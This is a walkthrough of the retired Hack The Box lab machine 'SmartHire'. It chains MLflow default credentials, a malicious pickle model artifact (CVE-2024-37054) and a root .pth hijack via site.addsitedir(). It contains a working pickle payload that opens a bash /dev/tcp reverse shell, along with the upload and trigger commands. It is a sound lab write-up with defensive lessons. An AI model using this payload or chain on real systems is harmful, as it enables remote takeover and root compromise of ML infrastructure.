---
title: "Hack The Box — SmartHire"
summary: "Find an MLflow registry with default credentials, replace a PyFunc model for a shell, then exploit a writable Python plugin directory to read the root flag."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Linux"
solvedAt: 2027-01-02
publishedAt: 2027-01-02
tags:
  - enumeration
  - virtual-hosts
  - mlflow
  - insecure-deserialization
  - remote-code-execution
  - python-pth
  - privilege-escalation
tools:
  - Nmap
  - ffuf
  - curl
  - Python 3
  - Netcat
cves:
  - CVE-2024-37054
htbUrl: "https://app.hackthebox.com/machines/SmartHire"
cover: "/images/writeups/hackthebox/machines/smarthire/cover.png"
coverAlt: "SmartHire machine artwork with a robot, a glowing brain and an orange circular frame"
featured: false
draft: false
---

> This write-up documents an authorized, retired Hack The Box machine. Retirement was verified on 2 January 2027 on the [official SmartHire page](https://app.hackthebox.com/machines/SmartHire): its status showed **Writeups Available**, with the explanation that writeups unlock once content is retired. Flag values, personal secrets and VPN details are omitted. The documented MLflow default credentials are included because they are required to reproduce the lab attack path.

## Executive summary

SmartHire is a recruitment application that trains candidate-scoring models from CSV uploads. Virtual-host enumeration reveals an MLflow registry at `models.smarthire.htb`. Its Basic authentication accepts `admin:password`, allowing access to model metadata and stored artifacts. After training a model through SmartHire, replacing its `python_model.pkl` artifact with a crafted pickle causes command execution when the application loads that model for a prediction. The resulting shell runs as `svcweb`.

The second trust boundary fails in a root-executable maintenance script. It calls `site.addsitedir()` on each plugin subdirectory, including one writable by `svcweb` through the `devs` group. A temporary `.pth` file executes Python as root and reads `/root/root.txt`.

This is the route validated during the solve: **vhost discovery → default credentials → model artifact replacement → prediction → svcweb → sudo and .pth → root flag**. The supplied synopsis already identified the intended vulnerabilities; the session was an AI-assisted validation of that path. The final step confirmed effective UID `0` and root file access, rather than opening an interactive root shell.

## Target information

| Item | Value |
| --- | --- |
| Target | `SmartHire` |
| Platform | Hack The Box |
| Difficulty | Medium |
| Operating system | Linux |
| Public services | SSH `22/tcp`, HTTP `80/tcp` |
| Main virtual host | `smarthire.htb` |
| Model registry | `models.smarthire.htb` |
| Confirmed MLflow version | `2.14.1` |
| Initial account | `svcweb`, UID `1000` |
| Relevant group | `devs`, GID `1002` |
| Root-executable script | `/opt/tools/mlflow_ctl/mlflowctl.py` |
| Writable plugin directory | `/opt/tools/mlflow_ctl/plugins/dev` |

Commands run in **Kali** unless explicitly marked **target shell**. Keep the same Kali terminal for the exported variables. Use a second terminal only for the listener. Model names, versions and run IDs are instance-specific; retrieve your own values instead of copying an example identifier.

## Enumeration

### Prepare the target and scan

Connect to the HTB Machines VPN and spawn your own instance. Replace the placeholder with its current IP:

```bash
mkdir -p ~/Documents/HackTheBox/SmartHire
cd ~/Documents/HackTheBox/SmartHire
export TARGET_IP='YOUR_TARGET_IP'

nmap "$TARGET_IP" -T5 -sVC -p- -oN nmap.txt
```

The original scan returned:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://smarthire.htb/
|_http-server-header: nginx/1.18.0 (Ubuntu)
```

`-T5` was used during the solve. If the VPN is lossy or the results are incomplete, repeat with `-T3` or `-T4`. The useful lead is the HTTP redirect, which supplies the hostname expected by nginx.

Edit `/etc/hosts`:

```bash
sudo nano /etc/hosts
```

Add the following line, replacing `YOUR_TARGET_IP` with the actual address:

```text
YOUR_TARGET_IP smarthire.htb
```

Open `http://smarthire.htb/`. Register a lab-only account through `/register`, using a unique username, company name and password. After login, the dashboard exposes **Train Model**, **Make Predictions** and a **CSV Format Guide**.

### Discover the model registry virtual host

The initial scan with `subdomains-top1million-5000.txt` and ffuf auto-calibration returned no matches:

```bash
ffuf -u "http://$TARGET_IP/" \
  -H 'Host: FUZZ.smarthire.htb' \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -mc all -ac -t 30 -o vhosts.json
```

That result does not prove that a second virtual host is absent. A short list based on the recruitment and model-management theme found the relevant service:

```bash
cat > vhosts-targeted.txt <<'EOF'
doesnotexist-check
mlflow
ml
models
model
registry
model-registry
tracking
api
dev
internal
admin
EOF

ffuf -u "http://$TARGET_IP/" \
  -H 'Host: FUZZ.smarthire.htb' \
  -w vhosts-targeted.txt -mc all -t 5
```

Relevant output:

```text
doesnotexist-check  [Status: 301, Size: 178, Words: 6, Lines: 8]
mlflow             [Status: 301, Size: 178, Words: 6, Lines: 8]
models             [Status: 401, Size: 137, Words: 11, Lines: 1]
registry           [Status: 301, Size: 178, Words: 6, Lines: 8]
```

The deliberately nonexistent hostname establishes the default response. `models` differs from it and requests authentication. Retaining `401` responses matters here; filtering only for successful HTTP responses would miss the lead.

Update the hosts entry:

```text
YOUR_TARGET_IP smarthire.htb models.smarthire.htb
```

### Authenticate to MLflow

Inspect the unauthenticated response, then try the credentials defined in the [MLflow 2.14.1 default configuration](https://github.com/mlflow/mlflow/blob/v2.14.1/mlflow/server/auth/basic_auth.ini):

```bash
curl -i http://models.smarthire.htb/

curl -sS -D - -o /dev/null \
  -u 'admin:password' http://models.smarthire.htb/
```

The credentials work. Open the same address in the browser and authenticate with them. The interface displays **MLflow 2.14.1**. These credentials are specific to the old configuration checked here; do not assume that current MLflow releases use the same defaults.

Before training, the registered-model search returned an empty JSON object:

```bash
curl -fSs -u 'admin:password' \
  'http://models.smarthire.htb/api/2.0/mlflow/registered-models/search?max_results=100' \
  | python3 -m json.tool
```

```json
{}
```

The selected `Default` experiment also had no runs. Authentication had succeeded, but the application had not yet created a model for the new account.

### Findings

- The web application and MLflow share an IP but use different HTTP Host headers.
- MLflow is accessible with its documented old default administrator credentials.
- A normal training operation is needed to establish the application's model and artifact location.
- Artifact read access alone does not establish code execution; the next steps verify replacement and the prediction trigger.

## Initial access

### Train a legitimate model first

The CSV guide requires `name`, `skills` and `experience`. Experience is numeric and measured in **months**. The optional columns are `education`, `position_applied` and `previous_company`. Comma-separated skills must remain inside quotes so they occupy one CSV field.

Create the training file:

```bash
cat > training.csv <<'EOF'
name,skills,experience,education,position_applied,previous_company
Alice Smith,"Python, SQL, Machine Learning",60,BSc,Data Scientist,ExampleCorp
Bob Jones,"JavaScript, React, Node.js",36,BSc,Full Stack Developer,ExampleLabs
Carol White,"Java, Spring Boot, PostgreSQL",84,MSc,Backend Developer,ExampleTech
David Green,"Python, Linux, Docker",24,BSc,DevOps Engineer,ExampleCloud
Emma Brown,"Excel, SQL, Data Analysis",12,BSc,Data Analyst,ExampleData
Frank Wilson,"Python, TensorFlow, Statistics",72,PhD,ML Engineer,ExampleAI
Grace Taylor,"HTML, CSS, JavaScript",18,BSc,Frontend Developer,ExampleWeb
Henry Clark,"Linux, Networking, Bash",48,BSc,System Administrator,ExampleOps
Ivy Martin,"Python, SQL, Pandas",30,MSc,Data Analyst,ExampleAnalytics
Jack Lewis,"Java, Docker, Kubernetes",96,MSc,Backend Developer,ExampleSystems
EOF
```

In **SmartHire → Train Model → Choose CSV File**, upload `training.csv` and complete the training action. The success panel gives the registered model name and version. Copy the full name from that panel into the variable below:

```bash
export MODEL_NAME='COPY_THE_FULL_MODEL_NAME_FROM_THE_DASHBOARD'

curl -fSs -u 'admin:password' \
  'http://models.smarthire.htb/api/2.0/mlflow/registered-models/search?max_results=100' \
  -o registry.json

python3 -m json.tool registry.json
```

The matching entry contains a `latest_versions` array with `version`, `status`, `run_id` and `source`. In this solve, `source` had the following shape:

```text
mlflow-artifacts:/0/RUN_ID/artifacts/model
```

### Derive the artifact URL from the current registry response

The following helper selects your named model and its highest version returned by the search. It constructs the HTTP artifact URL from the reported source, so no session-specific run ID needs to be copied into the commands:

```bash
python3 - <<'PY' > model.env
import json
import os
import shlex
from urllib.parse import urlsplit

with open("registry.json") as f:
    models = json.load(f).get("registered_models", [])

matches = [m for m in models if m["name"] == os.environ["MODEL_NAME"]]
if len(matches) != 1:
    raise SystemExit("Model not found: check MODEL_NAME and refresh registry.json")

versions = matches[0].get("latest_versions", [])
if not versions:
    raise SystemExit("No model version returned")

version = max(versions, key=lambda v: int(v["version"]))
if version.get("status") != "READY":
    raise SystemExit("The selected version is not READY")

source = urlsplit(version["source"])
if source.scheme != "mlflow-artifacts" or source.netloc:
    raise SystemExit("Unexpected artifact source; inspect the registry response")

values = {
    "MODEL_VERSION": version["version"],
    "RUN_ID": version["run_id"],
    "ARTIFACT_BASE": (
        "http://models.smarthire.htb/api/2.0/mlflow-artifacts/artifacts/"
        + source.path.lstrip("/")
    ),
}
for key, value in values.items():
    print(f"export {key}={shlex.quote(value)}")
PY
```

If the helper reports an error, correct it before continuing. Otherwise load its generated values:

```bash
source model.env
printf 'Version: %s\nRun: %s\nArtifacts: %s\n' \
  "$MODEL_VERSION" "$RUN_ID" "$ARTIFACT_BASE"
```

The version should match the dashboard's latest successful training. A later training operation changes these values; the recovery procedure is covered under **What did not work**.

### Inspect the model loader

List the model directory:

```bash
curl -fSs -u 'admin:password' --get \
  'http://models.smarthire.htb/api/2.0/mlflow/artifacts/list' \
  --data-urlencode "run_id=$RUN_ID" \
  --data-urlencode 'path=model' \
  | python3 -m json.tool
```

The directory contains:

```text
model/MLmodel
model/conda.yaml
model/metadata/
model/python_env.yaml
model/python_model.pkl
model/requirements.txt
```

Download the text configuration:

```bash
curl -fSs -u 'admin:password' \
  "$ARTIFACT_BASE/MLmodel" -o MLmodel.original
cat MLmodel.original
```

Relevant fields from the actual model:

```yaml
artifact_path: model
flavors:
  python_function:
    cloudpickle_version: 3.1.1
    code: null
    env:
      conda: conda.yaml
      virtualenv: python_env.yaml
    loader_module: mlflow.pyfunc.model
    python_model: python_model.pkl
    python_version: 3.10.12
    streamable: false
mlflow_version: 2.14.1
```

The loader uses the serialized Python object in `python_model.pkl`. The [CVE-2024-37054 advisory](https://github.com/advisories/GHSA-ghv6-9r9j-wh4j) describes arbitrary code execution through untrusted PyFunc model deserialization and lists 2.14.1 among the affected versions. The crucial application behavior is that a prediction loads an artifact that the registry credentials allow us to replace.

### Back up the artifact and prepare the listener

Keep the original file for this specific version:

```bash
curl -fSs -u 'admin:password' \
  "$ARTIFACT_BASE/python_model.pkl" \
  -o "python_model.v${MODEL_VERSION}.original.pkl"
```

Check your HTB VPN interface and set the callback IP to its actual address:

```bash
ip -4 addr show tun0
export LHOST='YOUR_TUN0_IP'
export LPORT='4444'
```

Start the listener in a **second Kali terminal**:

```bash
nc -lvnp 4444
```

### Build and upload the pickle payload

In the first Kali terminal, create the payload using only Python's standard library:

```bash
cat > build_payload.py <<'PY'
import os
import pickle
import subprocess

host = os.environ["LHOST"]
port = int(os.environ["LPORT"])

class Payload:
    def __reduce__(self):
        command = [
            "/bin/bash",
            "-c",
            f"bash -i >& /dev/tcp/{host}/{port} 0>&1",
        ]
        return subprocess.Popen, (command,)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f, protocol=4)

print(f"Created payload.pkl -> {host}:{port}")
PY

python3 build_payload.py
```

During serialization, `__reduce__()` supplies the callable and arguments that will reconstruct the object. Deserialization invokes that callable: here, `subprocess.Popen` starts Bash and connects its input/output to the listener. The generator only writes the payload; do not test it by loading the pickle on Kali. Protocol 4 is supported by the target's Python 3.10, and this payload does not embed a locally defined model class or require a local MLflow installation.

Upload it to the existing artifact URL. `curl --upload-file` uses HTTP `PUT`, matching the [MLflow artifact upload handler](https://github.com/mlflow/mlflow/blob/v2.14.1/mlflow/server/handlers.py):

```bash
curl -fSs -u 'admin:password' \
  --upload-file payload.pkl \
  -w '\nHTTP %{http_code}\n' \
  "$ARTIFACT_BASE/python_model.pkl"
```

The validated response was:

```text
{}
HTTP 200
```

If the upload fails, inspect that response before triggering a prediction. An optional read-back check confirms that the intended bytes are stored:

```bash
curl -fSs -u 'admin:password' \
  "$ARTIFACT_BASE/python_model.pkl" -o uploaded.pkl
cmp payload.pkl uploaded.pkl
```

`cmp` produces no output when the files match. The read-back comparison is a verification aid; the solve confirmed the replacement through the successful callback.

### Trigger loading through Make Predictions

Create a prediction CSV:

```bash
cat > prediction.csv <<'EOF'
name,skills,experience,education,position_applied,previous_company
Test Candidate,"Python, SQL, Linux",36,BSc,Backend Developer,ExampleCorp
EOF
```

In the SmartHire dashboard, click **Make Predictions** in the left-hand menu, upload `prediction.csv` and submit the prediction. This action must use the model whose artifact was just replaced. Uploading the CSV under **Train Model** creates another version instead.

The application may report a prediction error after the payload runs: the object returned by `subprocess.Popen` is not a valid MLflow Python model. Check the listener even if the web request fails. A callback was received during the solve:

```text
connect to [YOUR_TUN0_IP] from (UNKNOWN) [YOUR_TARGET_IP] SOURCE_PORT
bash: cannot set terminal process group (...): Inappropriate ioctl for device
bash: no job control in this shell
svcweb@smarthire:/var/www/smarthire.htb$
```

The job-control messages are expected for this basic reverse shell. In the **target shell**, confirm the account and retrieve the user flag:

```bash
id
hostname
cat /home/svcweb/user.txt
```

```text
uid=1000(svcweb) gid=1000(svcweb) groups=1000(svcweb),1001(mlflowweb),1002(devs)
smarthire
[USER_FLAG_REDACTED]
```

Submit the actual flag from your instance to HTB.

## Privilege escalation

### Inspect the sudo rule and maintenance script

Continue in the **target shell**:

```bash
sudo -n -l
cat /opt/tools/mlflow_ctl/mlflowctl.py
ls -ld /opt /opt/tools /opt/tools/mlflow_ctl
ls -la /opt/tools/mlflow_ctl
```

The sudo rule is:

```text
(root) NOPASSWD: /usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py *
```

This permits that specific script with arguments. It does not grant arbitrary `sudo python3.10 -c` execution. The script itself is root-owned; the opportunity is in the directories it trusts:

```python
from pathlib import Path
import sys
import site

BASE_DIR = Path(__file__).resolve().parent
PLUGINS_DIR = BASE_DIR / "plugins"

# make plugins importable
for path in PLUGINS_DIR.iterdir():
    if path.is_dir():
        site.addsitedir(str(path))

def print_usage():
    print("Usage: mlflowctl.py [status|backup-models|restart]")
    sys.exit(1)

def main():
    import mlflow_actions, backup_models

    if len(sys.argv) < 2:
        print_usage()

    action = sys.argv[1]

    if action == "status":
        mlflow_actions.check_status()
    elif action == "backup-models":
        print("[*] Running backup via backup_models plugin...")
        backup_models.run()
    elif action == "restart":
        mlflow_actions.restart()
    else:
        print(f"[!] Unknown action: {action}")
        print_usage()

if __name__ == "__main__":
    main()
```

`site.addsitedir()` does more than append a string to `sys.path`: it processes `.pth` files in the added directory. Lines beginning with `import` followed by whitespace are executed. This is documented behavior in [Python's site module](https://docs.python.org/3.10/library/site.html#site.addsitedir).

Here, the processing happens when the maintenance script calls `addsitedir()`, before `main()` imports the plugins or checks the action. The vulnerability is the privileged script treating a directory writable by a less-privileged group as a trusted site directory.

### Locate a writable plugin subdirectory

The script iterates over immediate children of `plugins`, so search at that exact depth:

```bash
PLUGIN_DIR=$(find /opt/tools/mlflow_ctl/plugins \
  -mindepth 1 -maxdepth 1 -type d -writable -print -quit)
printf 'Writable plugin directory: %s\n' "$PLUGIN_DIR"
```

Confirmed output:

```text
Writable plugin directory: /opt/tools/mlflow_ctl/plugins/dev
```

The parent `plugins` directory was not writable by `svcweb`. Its writable `dev` child is sufficient because that is one of the directories passed to `site.addsitedir()`. Placing the `.pth` in the parent directory would not follow this script's loading logic.

### Execute as root and read the root flag

Create a temporary `.pth`, invoke the allowed `status` action and remove the temporary file afterward:

```bash
if [ -n "$PLUGIN_DIR" ]; then
    PTH_FILE=$(mktemp --suffix=.pth "$PLUGIN_DIR/ilias-check-XXXXXX")
    if [ -n "$PTH_FILE" ]; then
        printf '%s\n' 'import os; print("Effective UID:", os.geteuid(), flush=True); print(open("/root/root.txt").read(), flush=True)' > "$PTH_FILE"
        sudo -n /usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py status
        rm -- "$PTH_FILE"
    fi
else
    echo "No writable plugin subdirectory found"
    ls -la /opt/tools/mlflow_ctl/plugins/*
fi
```

The executable `.pth` content is deliberately a single line beginning with `import`. The observed result was:

```text
Effective UID: 0
[ROOT_FLAG_REDACTED]

[*] Checking MLflow service status ...
[+] MLflow service status: active
[+] MLflow container status: 'Up ... minutes'
```

This proves code execution as root and access to the root flag. The surrounding shell remains `svcweb` because the privileged Python process exits after its work. Submit your instance's flag to HTB.

### Restore the model artifact

The block above removes its temporary `.pth`. After collecting the flags, restore the original model from the **first Kali terminal**, retaining the version and URL used for that replacement:

```bash
curl -fSs -u 'admin:password' \
  --upload-file "python_model.v${MODEL_VERSION}.original.pkl" \
  -w '\nHTTP %{http_code}\n' \
  "$ARTIFACT_BASE/python_model.pkl"
```

Restore each version that you actually modified, using its own artifact URL and backup. Do not copy one version's backup over another version. This cleanup prevents later predictions from triggering the callback again; it is a post-solve restoration step, not a prerequisite for the flags.

## What did not work

### The first wordlist produced no virtual-host matches

The 5,000-entry scan with auto-calibration completed without errors but showed no results. A small thematic list without auto-calibration exposed `models.smarthire.htb`. The evidence does not establish whether wordlist coverage or filtering caused the earlier miss. Comparing the responses against a nonexistent hostname resolved the uncertainty.

### The model registry was initially empty

The authenticated search returned `{}` before training. Training a normal CSV through the web application created the model and its artifact location. Repeated registry searches alone would not have created it.

### A prediction CSV was accidentally uploaded under Train Model

During the solve, this created **version 2** under the same registered model name, with a different run ID. The already-uploaded payload belonged to version 1. The recovery was to fetch `registry.json` again, rerun the model-selection helper, reload `model.env`, back up version 2's original pickle and upload `payload.pkl` to the new `ARTIFACT_BASE`.

Then the CSV was submitted through **Make Predictions**, producing the shell. If you repeat training at any point, refresh these values before replacing another artifact. A successful upload to an old run is not proof that the next prediction will load it.

### The dashboard's model-status panel lagged behind training

The left panel still said **No model trained yet** while the success panel displayed a model name and version. The registry response confirmed that the version existed and was `READY`. The API metadata was a better source of state than the stale panel.

## Attack path

1. Scan the instance and follow the HTTP redirect to `smarthire.htb`.
2. Register a lab account and enumerate virtual hosts; identify the distinct `401` from `models.smarthire.htb`.
3. Authenticate to MLflow 2.14.1 with the old default `admin:password` credentials.
4. Train a normal CSV, then retrieve the matching model version, run ID and artifact source.
5. Inspect `MLmodel`, back up `python_model.pkl` and replace it through the artifact upload API.
6. Submit a CSV through **Make Predictions** to trigger deserialization and receive a `svcweb` shell.
7. Read the user flag and inspect the allowed root maintenance script.
8. Place a temporary `.pth` in the writable plugin child directory and run the allowed `status` action.
9. Confirm effective UID `0`, read the root flag and remove the temporary hook.

## Lessons learned

- **An authenticated registry can still be an execution boundary.** Administrator credentials allowed artifact replacement, while the web service trusted and deserialized the resulting bytes. Separate model publication privileges from inference workloads and treat Python model artifacts as executable code.
- **A documented default remains dangerous when deployed unchanged.** Rotate bootstrap credentials and restrict access to internal model-management services. The registry's separate hostname provided routing, not isolation.
- **Root-owned entry scripts do not make writable dependencies safe.** Audit plugin directories, configuration hooks and group permissions. Privileged code should not process `.pth` files or import modules from paths writable by service accounts.
- **Follow state changes explicitly.** Model versions, runs and artifact paths change when training is repeated. Re-query the registry after such changes rather than assuming an earlier URL remains the one in use.
- **Record proof at each boundary.** The useful evidence was the distinct vhost response, authenticated registry metadata, successful artifact upload, `svcweb` identity and effective UID `0`. A prediction error alone would not establish failure or success.

## References

- [Hack The Box — SmartHire](https://app.hackthebox.com/machines/SmartHire)
- [GitHub Advisory Database — CVE-2024-37054](https://github.com/advisories/GHSA-ghv6-9r9j-wh4j)
- [MLflow 2.14.1 — default Basic authentication configuration](https://github.com/mlflow/mlflow/blob/v2.14.1/mlflow/server/auth/basic_auth.ini)
- [MLflow 2.14.1 — Python model loader](https://github.com/mlflow/mlflow/blob/v2.14.1/mlflow/pyfunc/model.py)
- [MLflow 2.14.1 — artifact request handlers](https://github.com/mlflow/mlflow/blob/v2.14.1/mlflow/server/handlers.py)
- [MLflow REST API](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [Python 3.10 — site and .pth processing](https://docs.python.org/3.10/library/site.html)
- [Python 3.10 — pickle and the reduction interface](https://docs.python.org/3.10/library/pickle.html#object.__reduce__)
